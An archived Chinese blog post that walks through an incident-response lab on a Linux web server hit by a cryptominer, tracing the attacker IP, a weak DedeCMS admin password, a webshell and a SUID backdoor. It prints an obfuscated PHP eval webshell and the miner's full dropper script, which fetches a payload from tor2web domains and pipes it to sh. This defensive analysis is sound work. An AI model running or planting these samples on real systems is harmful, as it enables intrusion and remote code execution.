---
title: 第五章-linux实战-挖矿（一）
author: 凉墨
blog_name: Liangmo_sec
blog_url: https://liangmosec.github.io/
source_url: https://liangmosec.github.io/2024/07/20/%E7%AC%AC%E4%BA%94%E7%AB%A0-linux%E5%AE%9E%E6%88%98-%E6%8C%96%E7%9F%BF%EF%BC%88%E4%B8%80%EF%BC%89
published_at: '2024-07-20'
archived_at: '2027-01-01'
category: 07-blueteam-defense
tags: []
summary: 简介12345678by:https://xj.edisec.net/challenges/48应急响应工程师在内网服务器发现有台主机 cpu 占用过高，猜测可能是中了挖矿病毒，请溯源分析，提交对应的报告给应急小组虚拟机账号密码
  root websecyjxy web 端口为 80811.黑客的IP是？ flag格式：...
license: 版权归原作者所有
content_hash: sha256:98985b2d7422fa42b922635fe18b20799789b29ec1f5a5f6813b9fe920901b08
---

> **原文标题**：第五章-linux实战-挖矿（一）
> **作者 / 博客**：凉墨（[Liangmo_sec](https://liangmosec.github.io/)）
> **原文链接**：<https://liangmosec.github.io/2024/07/20/%E7%AC%AC%E4%BA%94%E7%AB%A0-linux%E5%AE%9E%E6%88%98-%E6%8C%96%E7%9F%BF%EF%BC%88%E4%B8%80%EF%BC%89>
> **发布日期**：2024-07-20 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 简介

```
by:https://xj.edisec.net/challenges/48
应急响应工程师在内网服务器发现有台主机 cpu 占用过高，猜测可能是中了挖矿病毒，请溯源分析，提交对应的报告给应急小组
虚拟机账号密码 root websecyjxy web 端口为 8081
1.黑客的IP是？ flag格式：flag{黑客的ip地址}，如：flag{127.0.0.1}
2.黑客攻陷网站的具体时间是？ flag格式：flag{年-月-日 时:分:秒}，如：flag{2023-12-24 22:23:24}
3.黑客上传webshell的名称及密码是？ flag格式：flag{黑客上传的webshell名称-webshell密码}，如：flag{webshell.php-pass}
4.黑客提权后设置的后门文件名称是？ flag格式：flag{后门文件绝对路径加上名称}，如：flag{/etc/passwd}
5.对黑客上传的挖矿病毒进行分析，获取隐藏的Flag
```

### 1.黑客的IP是？ flag格式：flag{黑客的ip地址}，如：flag{127.0.0.1}

日志文件在/www/admin/websec_80/log/下
`awk '{print $1}' nginx_access_2023-12-22.log|sort|uniq -c|sort -nr`

![image-20240720162458339](./images/01.webp)

```
flag{192.168.10.135}
```

### 2.黑客攻陷网站的具体时间是？ flag格式：flag{年-月-日 时:分:秒}，如：flag{2023-12-24 22:23:24}

![image-20240720162639795](./images/02.webp)

站点是dedecms

![image-20240720162702220](./images/03.webp)

![image-20240720162930851](./images/04.webp)

管理员用户存在弱口令admin/12345678
黑客创建了hacker用户

```
flag{2023-12-22 19:08:34}
```

### 3.黑客上传webshell的名称及密码是？ flag格式：flag{黑客上传的webshell名称-webshell密码}，如：flag{webshell.php-pass}

![image-20240720165136305](./images/05.webp)

```php
<?php
eval(gzuncompress(base64_decode('eJxLLUvM0VCJD/APDolWT85NUY/VtAYARQUGOA==')));
?>
```

将eval改成echo运行得到源码

![image-20240720165636304](./images/06.webp)

```
eval($_POST['cmd']);
```

```
flag{404.php-cmd}
```

### 4.黑客提权后设置的后门文件名称是？ flag格式：flag{后门文件绝对路径加上名称}，如：flag{/etc/passwd}

`history`

![image-20240720163911561](./images/07.webp)

```
flag{/usr/bin/find}
```

### 5.对黑客上传的挖矿病毒进行分析，获取隐藏的Flag

![image-20240720165806203](./images/08.webp)

```
R=$(shuf -i 1-29 -n 1);
sleep ${R:-0};
BP=$(dirname "$(command -v yes)");
BP=${BP:-"/usr/bin"};G1="curl";
if [ $(curl --version 2>/dev/null|grep "curl "|wc -l) -eq 0 ];then
  G1="echo";for f in ${BP}/*;
  do
    strings $f 2>/dev/null|grep -q "CURLOPT_VERBOSE" && G1="$f" && break;
  done;
fi;
G2="wget";
if [ $(wget --version 2>/dev/null|grep "wgetrc "|wc -l) -eq 0 ];then
  G2="echo";
  for f in ${BP}/*;
  do
    strings $f 2>/dev/null|grep -q "to <bug-wget@gnu.org>" && G2="$f" && break;
  done;
fi;
if [ $(cat /etc/hosts|grep -i "onion.\|timesync.su\|tor2web"|wc -l) -ne 0 ];then
  echo "127.0.0.1 localhost" > /etc/hosts >/dev/null 2>&1;
fi;
C=" -fsSLk --connect-timeout 26 --max-time 75 ";
W=" --quiet --tries=1 --no-check-certificate --connect-timeout=26 --timeout=75 ";
H="https://an7kmd2wp4xo7hpr";
T1=".tor2web.su/";
T2=".d2web.org/";
T3=".onion.sh/";
P="src/ldm";
($G1 $C $H$T1$P||$G1 $C $H$T2$P||$G1 $C $H$T3$P||$G2 $W $H$T1$P||$G2 $W $H$T2$P||$G2 $W $H$T3$P)|sh &
```

拼接执行了ldm程序 跟进查看 ldm文件

```
nohup python2 -c "import base64;exec(base64.b64decode('aW1wb3J0IHRpbWUKd2hpbGUgMToKICAgIHByaW50KCJmbGFne3dlYnNlY19UcnVlQDg4OCF9IikKICAgIHRpbWUuc2xlZXAoMTAwMCk='))" >/dev/null 2>&1
```

![image-20240720170307445](./images/09.webp)

```
flag{websec_True@888!}
```
